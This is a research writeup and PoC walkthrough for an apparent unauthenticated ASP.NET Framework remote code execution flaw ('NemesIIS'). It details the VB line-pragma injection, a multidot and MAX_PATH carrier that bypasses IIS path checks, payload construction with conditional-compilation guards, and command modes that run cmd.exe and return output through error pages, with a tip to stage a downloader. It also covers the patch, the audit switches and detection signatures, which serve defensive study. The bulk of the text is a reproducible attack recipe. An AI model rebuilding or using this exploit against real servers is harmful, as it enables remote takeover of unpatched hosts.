# NemesIIS (CVE-2026-142748) — Combined Research Writeup + PoC Walkthrough

> Authorized n-day research, isolated lab. Target `10.211.55.13` (`MIKEJONES-3414W`,
> Windows ARM64, IIS 10, .NET Framework 4.8, unpatched). Admin on the box via SSH.
> Benign payloads only (identity reads / marker files). This document combines
> `research/notes/{notes,claude-notes,claude-working}.md`, the patch analysis under
> `research/patch-analysis/`, and the packaged exploit `nemesiis-poc/nemesiis.py` into one
> end-to-end account: what the bug is, how the single request works, exactly what the PoC
> sends, what is and isn't a precondition, and every caveat discovered along the way.

---

## 1. TL;DR

- **CVE-2026-142748 ("NemesIIS")** is an unauthenticated, single-request **remote code
  execution** in ASP.NET Framework runtime compilation (CWE-94, CVSS 3.1 = 9.8). .NET 5+/Core
  are not affected. Patched by **KB5137287** (2026-12-08); vulnerable baseline **KB5127687**
  (2026-10-13). `System.Web.dll` 4.8.4805 → 4.8.4813; `System.dll` 4.8.4803 → 4.8.4813.
- **Root cause (the sink):** when ASP.NET compiles a page at request time, it writes the
  page's path into a CodeDOM **line pragma** (`#ExternalSource("<path>", N)` for VB). Pre-patch
  that filename is emitted **unsanitized**. A path that ends in a Unicode quote `”` (U+201D) plus
  a Unicode line separator (U+2028) **breaks out of the directive and injects attacker VB source**
  into the unit the compiler then builds and runs.
- **The carrier (the hard part):** get that breakout sequence into the compiled page's *path
  identity* **while the same request still resolves to a real, compilable page.** This is solved
  with a **multidot (`....`) traversal** that is a no-op on the physical filesystem (so a real
  `.aspx` is read and compiled) but is left literal in ASP.NET's virtual-path identity (so the
  attacker bytes survive into the pragma), combined with a **`MAX_PATH` long-path validation gap**
  that stops IIS from rejecting the overlong, non-canonical physical path.
- **Status: fully proven end-to-end on the lab box, no-plant, single request.** Verified across
  Classic *and* Integrated pipelines, cookie *and* cookieless sessions, three independent IIS
  apps plus a default-filter `/owa`. Executes as the app-pool identity (`iis apppool\...`).
- **Real preconditions (and only these):** the reachable endpoint is **(1) runtime-compiled**
  (not fully precompiled/published), **(2) VB-backed** (`.aspx`/`.ashx`/`.asmx`), and **(3) the
  host is unpatched**. Pipeline mode, cookieless sessions, and the config knobs are **not** gates.
- **Working exploit:** `nemesiis-poc/nemesiis.py`, stdlib-only Python, three modes
  (`--marker`, `--cmd`, `--interactive`). No planted page, no writable web root, no web shell.

---

## 2. The two pieces this writeup joins

| Piece | Where | What it establishes |
|---|---|---|
| Patch diff / root-cause | `research/patch-analysis/` (`diffs/*.cs.diff`, `decompiled/`, `early-notes/analysis.txt`) | The exact changed methods: the sink (`GenerateLinePragmaStart` / `SanitizePragmaFileName`) and the physical-path gate (`IsSuspiciousPhysicalPath` + new suffix check). |
| Mechanism reconstruction | `research/notes/notes.md`, `research/notes/claude-notes.md`, `research/notes/claude-working.md` | The request→pragma pipeline, the VB breakout grammar, the multidot + long-path carrier, and a long trail of dead ends that were ruled out on the box. |
| Working exploit | `nemesiis-poc/nemesiis.py`, `README.md`, `TEST-MATRIX.md` | A no-plant single-request RCE, with payload engineering (guarded `Dim z=`, `Chr()` metachar encoding) and a live pass/fail matrix. |

Two early-note corrections that shaped everything downstream:
1. `<compilation urlLinePragmas>` **defaults to `false`**, not `true`. So the default sink is the
   **MapPath branch** of `CreateCodeLinePragmaHelper`, not the straight HTTP-line-pragma branch.
2. `relaxedUrlToFileSystemMapping` **defaults to `false`**, and the default is the *vulnerable*
   setting — `relaxed=true` actually **closes** the long-path hole (see §5.3). A large batch of
   "long path 404" negatives were produced under `relaxed=true` and had to be retired.

---

## 3. The sink — CodeDOM pragma-filename injection

### 3.1 How the path reaches the compiler

Every request that maps to a runtime-compiled page walks this pipeline (vulnerable build
KB5127687 line refs):

```
HttpApplication.MapHandlerExecutionStep.Execute()
  → MapHttpHandler(ctx, verb, request.FilePathObject, physicalPath)              // ~13712
    → PageHandlerFactory.GetHandlerHelper(ctx, verb, virtualPath, physicalPath)  // ~110019
      → BuildManager.CreateInstanceFromVirtualPath(virtualPath, typeof(Page))    // ~110021
        → GetVPathBuildResultWithNoAssert → CreateBuildProvider(virtualPath)     // ~321081
           buildProvider.VirtualPathObject = virtualPath
          → parser emits CreateCodeLinePragma(buildProvider.VirtualPath, line)
            → BaseCodeDomTreeGenerator.CreateCodeLinePragmaHelper(...)
              → #ExternalSource("<vpath-derived string>", N)
```

**The pragma filename is derived from `request.FilePath` (the virtual-path form).** So the whole
problem reduces to: *make `request.FilePath` carry the breakout while the request still routes to
and compiles a real page.*

### 3.2 `CreateCodeLinePragmaHelper` — three branches, one default

Decompiled (KB5127687 ~317041). **This method is byte-identical in the patched build** — it is
*not* where the fix lives; the fix is downstream in codegen.

```csharp
internal static CodeLinePragma CreateCodeLinePragmaHelper(string virtualPath, int lineNumber)
{
    string text = null;
    if (UrlPath.IsAbsolutePhysicalPath(virtualPath))      // C:\… , C:/… or UNC  → emitted VERBATIM
        text = virtualPath;
    else if (_urlLinePragmas)                              // config urlLinePragmas=true (NOT default)
        text = ErrorFormatter.MakeHttpLinePragma(virtualPath);
    else {                                                 // DEFAULT branch
        try {
            text = HostingEnvironment.MapPathInternal(virtualPath);
            if (!File.Exists(text))
                text = ErrorFormatter.MakeHttpLinePragma(virtualPath);
        } catch { text = ErrorFormatter.MakeHttpLinePragma(virtualPath); }
    }
    return new CodeLinePragma(text, lineNumber);
}
```

The working exploit uses the **default MapPath branch**: a tainted virtual path is mapped to a
**physical** string that still contains the breakout, `File.Exists` is **true** (because the
`....` traversal aliases a real file — §5), so that physical string is passed straight to
`CodeLinePragma.FileName`. `AddChecksumPragma` is a second, unconditional sink on the same string
when debug is on (see §6).

> (A `IsAbsolutePhysicalPath` "raw branch" variant also exists — if `FilePath` itself is a rooted
> `C:/…` path it is emitted with no MapPath and no `File.Exists` at all. It's a valid alternate
> sink but not what the packaged PoC uses; see §8.)

### 3.3 The VB breakout grammar

`VBCodeGenerator.GenerateLinePragmaStart` writes `#ExternalSource("<path>", <N>)` with `<path>`
raw. The injected tail, in logical characters:

```
…<realprefix>  ”            U+201D  → VB QuoteSnippetString normalizes it to "  → CLOSES the string
               , 1)          forged line-number arg + closing paren → directive is now well-formed
               U+2028        VB-recognized line terminator → ENDS the #ExternalSource line
               <injected VB>
               U+2028        line terminator
               rem           comments out the generator's own trailing   ", N)
```

So the emitted source parses as:

```vb
#ExternalSource("<realprefix>", 1)      ' well-formed directive, string = <realprefix>
<injected VB>                           ' runs
rem ", 72)                              ' comment swallows the generator's tail
```

This matches, byte for byte, Microsoft's Azure-WAF block regex
(`[quote][ws?][comma][digits][type-suffix?][ws?][paren][ws?][line-term]`) and Corelight's
`shared sub new | #end externalsource` signature.

### 3.4 Why this is **VB-only** (a structural scope limit, not a choice)

`U+201D (”)` is simultaneously **(a) a legal Windows path character** and **(b)** normalized by VB
to a string delimiter. C# needs an **ASCII `"`** to close its string literal — and ASCII `"` is an
*invalid* Win32 path char (it's in `s_InvalidPhysicalPathChars`), so it can never ride a mapped
physical path. Live test against a C# WebForms page produced **`CS1578` ("Filename, single-line
comment or end-of-line expected")** and no execution: the `”` isn't a C# delimiter, the C# string
runs on, and U+2028 ends the `#line` directive invalidly with the injected code trapped inside it.
Microsoft patched the C# generator too (`SanitizePragmaFileName`), so that's defense-in-depth —
but there is **no practical C# carrier** for this flaw. VB is the real exposure.

---

## 4. The carrier — taint and resolution at the same time

The naïve attack (append `”,1)…rem` to a page name) fails: a path ending in `”` doesn't match the
`*.aspx` handler, and the physical-file lookup rejects the breakout bytes. Every short/naive probe
404s. The breakthrough is a path form that is **two different strings at two layers**:

- **Physically** (what `MapPath` → `GetFullPath` → `File.Exists` and the compiler read): a real,
  existing `.aspx`.
- **Virtually** (what `System.Web.VirtualPath` keeps, and what becomes the pragma filename): the
  attacker directory + breakout, uncollapsed.

### 4.1 The multidot (`....`) no-op — leg 1 (resolution + length)

Carrier target (conceptual):

```
/APP/DIR/<pad + VB breakout>/..../REAL_PAGE.aspx
```

Mapped to physical, this looks like:

```
C:\inetpub\wwwroot\mail\auth\<~230 attacker chars>\....\logon.aspx
```

- **Physical layer:** legacy Win32 `Path.GetFullPath` treats the `<attacker-dir>\....` pair as a
  parent/no-op — the 4-dot segment pops the preceding attacker directory, so the path canonicalizes
  back to the real `C:\…\mail\auth\logon.aspx`. `File.Exists` is true; the compiler reads the real
  page bytes. *(Confirmed on-box: `File.Exists("…\rlab\...\..\diag.aspx") == True`, and trailing-dot
  padding `"…\diag.aspx" + "."*230` also resolves because Win32 trims trailing dots.)*
- **Virtual layer:** `System.Web`'s own `UrlPath.Reduce` (KB5127687 ~84209) only recognizes a dot
  segment when the dots are bounded by `/` or end-of-string — it collapses `.` and `..` but
  **leaves `...`/`....` as a literal directory on every 4.8 build**. So the virtual-path identity
  keeps `…/auth/<230+breakout>/..../logon.aspx` intact → the breakout survives into the pragma.

This desync is the heart of the exploit. It is **pipeline-independent** and needs no cookieless
token — the multidot alone provides resolve-vs-taint (verified: see §7 matrix).

> Caveat on the legacy switch: this `....` no-op does **not** require
> `Switch.System.IO.UseLegacyPathHandling`. It was verified firing with the switch absent/false.
> That removes a fragile dependency people often assume is needed.

### 4.2 The `MAX_PATH` long-path gap — leg 2 (filter bypass)

Every unauthenticated request hits `IServerConfig.MapPath → MapPathActual →
FileUtil.IsSuspiciousPhysicalPath(path)`, which throws "Cannot map path" if the physical path looks
suspicious. Two branches (`_maxPathLength = 259`):

- **Path ≤ 259:** `string.Compare(path, Path.GetFullPath(path)) != 0` → **any** non-canonical
  segment (including `....`) makes them differ → **suspicious → rejected.** *This is why every
  short breakout probe 404'd.*
- **Path > 259 (`pathTooLong`):** walks back over `\` boundaries; as soon as a **prefix** is a
  valid ≤259 canonical path it does `return false` (not suspicious) and **never validates the
  suffix.** That is the gap.

So the carrier is deliberately sized — the **~230-char component** pushes the mapped physical path
**over 259** on a standard web root, taking the `pathTooLong` branch where the tainted suffix is
waved through. (README guidance: keep the component ≈ 226–232; too short → bare IIS 400 before the
gap, too long → per-segment http.sys limit.)

**Important correction on the `\..` rule (from the working-PoC author).** The long-path branch
*does* contain an early `IndexOf("\\..")` traversal check — but it is an **exact-parent** test:

```csharp
num = physicalPath.IndexOf("\\..");
if (num >= 0 && (atEnd || physicalPath[num+3] == '\\')) return true;   // only \..\  or  \.. at end
```

For `\....\`, the character at `num+3` is another `.` (not `\`), so the exact-parent condition is
**false** and the multidot segment slips past. There is no second scan. This is why `....` is
load-bearing and a plain `\..\` would be blocked. (An earlier researcher conclusion that the
physical string had to be strictly traversal-free was corrected here — `\....\` specifically
evades the check.)

### 4.3 Putting the two legs together

```
request  /mail/auth/<230: pad + ”,1)⟨U+2028⟩…VB…⟨U+2028⟩rem>/..../logon.aspx
   │
   ▼  MapPath → physical
C:\inetpub\wwwroot\mail\auth\<230…breakout>\....\logon.aspx      (length > 259)
   │                                              │
   │ leg 2: IsSuspiciousPhysicalPath takes the    │ leg 1: GetFullPath pops <230…>\.... →
   │ pathTooLong branch, valid short prefix,      │ resolves to the REAL logon.aspx;
   │ suffix never validated → NOT rejected        │ File.Exists == true → compilation proceeds
   ▼                                              ▼
CreateCodeLinePragmaHelper → MapPath branch → emits the tainted physical string verbatim
   │
   ▼  VB codegen (leg 3: the sink)
#ExternalSource("C:\...\<230 pad>”,1)
Dim z=<payload>
rem\....\logon.aspx", 72)
   │
   ▼
U+201D closes the string, ⟨U+2028⟩ ends the line → injected VB compiles and runs → RCE
```

All three legs map onto the public detection anchors: the noncanonical dot-dir / 8.3 / trailing-dot
is **length + resolution**, the Unicode quote + U+2028 is the **sink**, and `MAX_PATH` is the
**filter bypass**.

---

## 5. What the PoC actually sends — `nemesiis-poc/nemesiis.py`

Stdlib-only, raw sockets (so the exact bytes are controlled). Flow:

1. **Recon GET** to the target URL; follow the normal `302` to read the app root and, if present, a
   real cookieless `(S(<id>))` token from the `Location` header (only used in `--use-cookieless`).
2. **Build the payload** (`make_payload`) — the guarded universal VB declaration (§5.1).
3. **Build the carrier path** (`carrier_path`) — `{app_root}{(S(token))?}{/dir}/{quoted-component}/..../{leaf}`,
   with the leaf validated to end in `.aspx`/`.ashx`/`.asmx`. The component is URL-encoded
   (`%E2%80%9D` = U+201D, `%E2%80%A8` = U+2028; parens/commas kept literal).
4. **Fire one GET**, parse the response for the compiler-error signature or returned output.

### 5.1 The guarded payload (`make_payload`)

Decoded component (default 230 chars = payload + random/`P` padding):

```
<6 random A-Z><P…pad…>”,1) U+2028
#If Not N Then U+2028
Dim z=<statement> U+2028
#Const N=True U+2028
#End If U+2028
rem
```

Two engineering problems this solves:

- **One source path → dozens of pragmas.** A WebForms page emits many `#ExternalSource` lines for
  the same path (class-level around `<script>` members, method-level in `__BuildControlTree`/render).
  The injected text is therefore pasted dozens of times. The **`#If Not N Then … #Const N=True …
  #End If`** guard makes only the **first** occurrence define the declaration; `#Const N=True` flips
  the symbol for the rest of that generated source so every later copy sits inside a false
  conditional and produces no syntax error. This fixed the "84 pragmas in logon.aspx" failures.
- **Class vs method context.** A static constructor is invalid at method-level pragma sites; a bare
  statement is invalid at the first class-level site (`BC30188`/`BC30289`). **`Dim z=<expression>`**
  is legal **both** as a class field initializer *and* a method-local, so it compiles wherever the
  first pragma lands. A field initializer runs when ASP.NET instantiates the page; a local runs when
  that generated method executes.
- **Randomized 6-char prefix** = a fresh virtual compilation key per request, so ASP.NET doesn't
  serve a cached compiled type (whose initializer already ran) — the side effect repeats.

### 5.2 Runtime metacharacter encoding (`vb_string`)

Anything a command needs that would corrupt the HTTP/`MapPath` structure — `/ \ : " % # ?` and the
smart quotes themselves — is **generated at runtime**, never placed in the URL:

- plain runs → wrapped in `”…”` (U+201D delimiters, VB string literals after normalization);
- unsafe/non-ASCII chars → `Chr(<code>)`, newline → `Chr(13)&Chr(10)`;
- joined with `String.Concat(...)` (chunked ≤ 4 args per call).

Consequence: the raw request contains **no** slash/backslash/colon/quote/`%`/`#`/`?` in the decoded
component, so it never disturbs path parsing and needs **no** relaxed `requestPathInvalidCharacters`
setting. (This also sidesteps the `?`/backslash-through-http.sys wall that blocked the alternate
query carrier — see §8.)

### 5.3 Command modes

| Mode | Injected VB | Channel | Needs detailed errors? |
|---|---|---|---|
| `--marker NAME` (default) | field/local initializer running `cmd /c echo NEMESIIS>%TEMP%\NAME` | side-effect file | no |
| `--cmd COMMAND` | `Diagnostics.Process.Start("cmd","/c "+COMMAND)` | blind | no |
| `--interactive` | `CInt(String.Concat(CreateObject("WScript.Shell").Exec("cmd /c …").StdOut.ReadAll(), "N"))` | stdout returned via a forced `ArgumentException`/conversion error, scraped from the detailed error page | **yes** |

`--interactive` turns a compiler/runtime exception into an exfil channel: it feeds command stdout
into a conversion that throws, and the error page echoes the string back — no web shell, no writable
web root. `--dry-run` and `--print-request` build and print the exact request target without
sending.

The **230-char component is also the payload budget**; the tool rejects an overlong command before
sending. For a larger action, stage a short downloader via `--cmd`.

---

## 6. `debug="false"` — a real gate (not just defense-in-depth)

With `debug="true"`, `AssemblyBuilder.AddCodeCompileUnit` **always** emits
`#ExternalChecksum("<path>","{guid}","<hash>")` **before** any `#ExternalSource`. A source-shaped
tail (`”,1)…`) is invalid inside a checksum directive → **`BC30217`** aborts the compile *before*
the injected code is reached.

The researchers exhaustively checked for a debug=true bypass and concluded **there is no stock
checksum-safe payload**: a single filename can't simultaneously satisfy `#ExternalChecksum`'s
required three string arguments and `#ExternalSource`'s required string+integer grammar; the
malformed checksum is rejected before any conditional-compilation guard runs, and `urlLinePragmas`
only changes the checksum's filename form, it doesn't skip emission. So `debug="false"` is a genuine
precondition — and it is the production default. (The PoC detects `BC30217` and reports the
debug-mode gate rather than a false success.)

---

## 7. Scope — the real gates, and what is *not* a gate

A long A/B campaign (same physical dir, same web.config, varying one factor) settled the scope.

**Live matrix (`nemesiis-poc/TEST-MATRIX.md`, all benign `--marker`/`--cmd`/`--interactive`):**

| IIS profile | `--marker` | `--cmd` | `--interactive` |
|---|---|---|---|
| Classic, cookieless (`/mail`, `/rlab`) | PASS | PASS | PASS (`iis apppool\…`) |
| Integrated, cookieless (`/rlabi`) | PASS | PASS | PASS |
| Classic, cookie sessions (`/rlabn`) | PASS (HTTP 200) | PASS | PASS |
| Integrated, cookie sessions (`/rlabni`) | PASS (HTTP 200) | PASS | PASS |
| Integrated, default path filtering (`/owa`) | PASS | PASS | PASS (`defaultapppool`) |

**NOT gating (verified both ways):**
- **Pipeline mode** — Classic *and* Integrated both fire (the multidot carrier doesn't use the
  Classic-only stale split).
- **Cookieless sessions** — not required; the non-cookieless rows carry no `(S())` segment at all.
  The `(S(token))` is only load-bearing *when the app is itself cookieless* (to survive the session
  strip), and then it must be a **real 24-char id** (a fake `aaaa…` isn't stripped by the native
  filter → no split → 404).
- **`debug` / `relaxedUrlToFileSystemMapping`** — their *vulnerable* values (`false`/`false`) are the
  defaults.

**Genuinely gating (the only three):**
1. **Runtime-compiled endpoint** — a fully precompiled/published (non-updatable) app serves the page
   from `bin\*.dll` and never runs request-time CodeDOM; carrier → HTTP 400, no execution.
   *(Updatable `-u` precompile leaves markup runtime-compiled and stays vulnerable.)*
2. **VB** — C# is structurally immune (§3.4).
3. **Unpatched** (pre-KB5137287).

**Net exposure:** *any unpatched IIS site with one reachable runtime-compiled **VB** `.aspx`/`.ashx`/
`.asmx`, on either pipeline, cookie or cookieless.* The attacker needs just one such endpoint, not a
wholly-VB app. That is materially broader than the "legacy webmail niche" framing, but narrower than
"any unpatched ASP.NET site" (C#-only and fully-published apps are out of scope for this carrier).

---

## 8. The alternate carrier that was *not* used (cookieless "stale pointer") — and why

Public detection names (Corelight **sid:7709905** "IIS Cookieless Session Stale Pointer",
**sid:7709908** "Full Chain Pre-Auth RCE via Cookieless VB Injection") point at a **query-promotion**
carrier distinct from the multidot one. Mechanism, reconstructed and partially confirmed:

- `HttpRequest.FilePathObject` (when `_computePathInfo==true`) computes `FilePath =
  Path.Substring(0, cachedLen)`, where `cachedLen` is frozen at the **first** `GetFilePathData()`.
- `CookielessHelperClass.RemoveCookielessValuesFromPath()` strips `/(token)` and **re-appends the
  original query** from the raw URL *after* the split length was cached → the stale length cuts past
  the real `.aspx` boundary and **promotes query bytes into `FilePath`.**
- On an independent rig this was measured exactly: **`promotion = len(fake)+1`, dead linear** (fake
  `.aspx` stem lengths 8/40/120/240 → 9/41/121/241 promoted query bytes). The fake filename length is
  the sole lever.

**Why it is *not* in the working PoC (caveats):**
- On this 4.8 ARM64 build the query shapes that promote bytes into `FilePath` then **404 before
  `BuildManager`** — a transparent logging `VirtualPathProvider` recorded **zero** VPP calls in
  either the app or the root for every query-carrier shape, while the direct multidot alias generated
  the expected `EXISTS`/`GET`/`HASH` calls. So the promoted "final name" never reaches codegen; the
  failure is an upstream config-path selection, not a tunable offset.
- The `?`-cancellation the query carrier needs requires `/`, `\`, `%2F` or `%5C` in the query, which
  **http.sys drops before the pipeline** on the test rigs.
- The multidot carrier is simpler, pipeline- and cookieless-independent, and fully proven — so it is
  the packaged carrier. **Keep the stale-split/query narrative separate and treat it as unverified
  on this build**; it may need a specific pre-4.6.2 `System.Web` path-cache behavior or an exact
  cache-length arrangement not reproduced here.

Patch confirmation that the two are orthogonal: **zero cookieless methods changed** in the fix
(`RemoveCookielessValuesFromPath`, `IsValidHeader`, the `AspFilterSessionId`/`RewritePath`
reconciliation are byte-identical across builds). The patch seals the **sink** and the
**physical-path** leg; it leaves cookieless delivery intact but harmless once the sink no longer
emits raw filenames. A broader `_computePathInfo=true` reachability note: a public
`HttpContext.RewritePath` (e.g. an app/module or a route that calls it) can also reach the stale
state in Integrated mode — but a **stock** `UrlRoutingModule`/route match alone does **not** (it uses
`RemapHandler`, not `RewritePath`), so don't label an Integrated target vulnerable via the stale
split without a concrete `RewritePath` caller.

---

## 9. The patch (KB5137287) — layered, and the switches to audit

Diffs in `research/patch-analysis/diffs/System-4.8.cs.diff` and `System.Web-4.8.cs.diff`. The fix is
defense-in-depth across the whole chain:

**`System.dll` (the sink):**
- `VBCodeGenerator.GenerateLinePragmaStart` / `GenerateChecksumPragma` and the C# equivalents now
  call **`CodeLinePragma.SanitizePragmaFileName(...)`** before emitting the filename.
- **New `CodeLinePragma.SanitizePragmaFileName`** returns `string.Empty` if the value contains any
  control char, `"`, `“`, `”`, `＂`, U+2028 or U+2029 — i.e. the breakout chars are stripped at
  emission, catching all three `CreateCodeLinePragmaHelper` branches.
- `CodeLinePragma`/`CodeChecksumPragma` `FileName` getters/setters and the checksum constructor
  sanitize too; VB/C# `QuoteSnippetString` also gains U+0085 (NEL) handling.

**`System.Web.dll` (the physical-path leg + URI handling):**
- **New `FileUtil.IsSuspiciousPhysicalPathSuffix` + `IsShortFileNameSegment`** inserted at the exact
  `return false` in the `pathTooLong` walk-back — they now validate the suffix for control chars,
  NEL/NBSP, trailing dot/space segments, empty segments, and 8.3 `~1` short-name segments.
- `ErrorFormatter.MakeHttpLinePragma` now escapes `%`/`#`/`?` and rejects bidi controls;
  `GetVirtualPathFromHttpLinePragma` rejects URI query/fragment.

**Opt-out switches an audit must confirm are NOT set** (hardening is default, including before
appSettings finish loading):
- `Switch.System.CodeDom.Compiler.DoNotSanitizeCodeDomPragmaFileName`
- `Switch.System.Web.UseLegacySuspiciousPhysicalPathCheck`
- `aspnet:UseLegacySuspiciousPhysicalPathCheck`

The CLR 2.0 assemblies (.NET 3.5) carry the equivalent changes (selected-method IL diffs confirm).
**Do not apply one file-version threshold universally** — use the per-product KB map in
`research/patch-analysis/update-map.json` (e.g. Server 2022 3.5+4.8 → KB5137287; 2022 4.8.1 →
KB5137284; 2016 4.8 → KB5137295; 2019 → KB5137289; 2025 → KB5137282).

---

## 10. Detection

On-wire signatures from the public detection packages (all keyed on the **decoded** request URI,
because the breakout rides in the URL):
- Azure WAF `DetectVbFilenameBreakoutUri*` — `[quote][ws?][comma][digits][type-suffix?][ws?][paren]
  [ws?][line-term]` with quote ∈ `" ” “ ＂ %u0022 %u201c %u201d %uff02` and line-term ∈
  `\0 \r \n U+0085 U+2028 U+2029` (+ `%u`/percent-encoded forms).
- Corelight: `noncanonical_directory_RE = /[\/\\](\.\.\x20+|\.{3,}\x20*)[\/\\]/` (3+ dots or
  `..`+space — plain `/../` is **not** a trigger), `vb_structure_RE =
  /shared\s+sub\s+new|#end\s+externalsource/`, plus full-chain anchors `/(`, `%e2%80`, `/...`,
  `WinSxS`, `\..`.

These flag *suspicious traffic*, not confirmed exploitation — all public sources disclose the sink
grammar but withhold the carrier.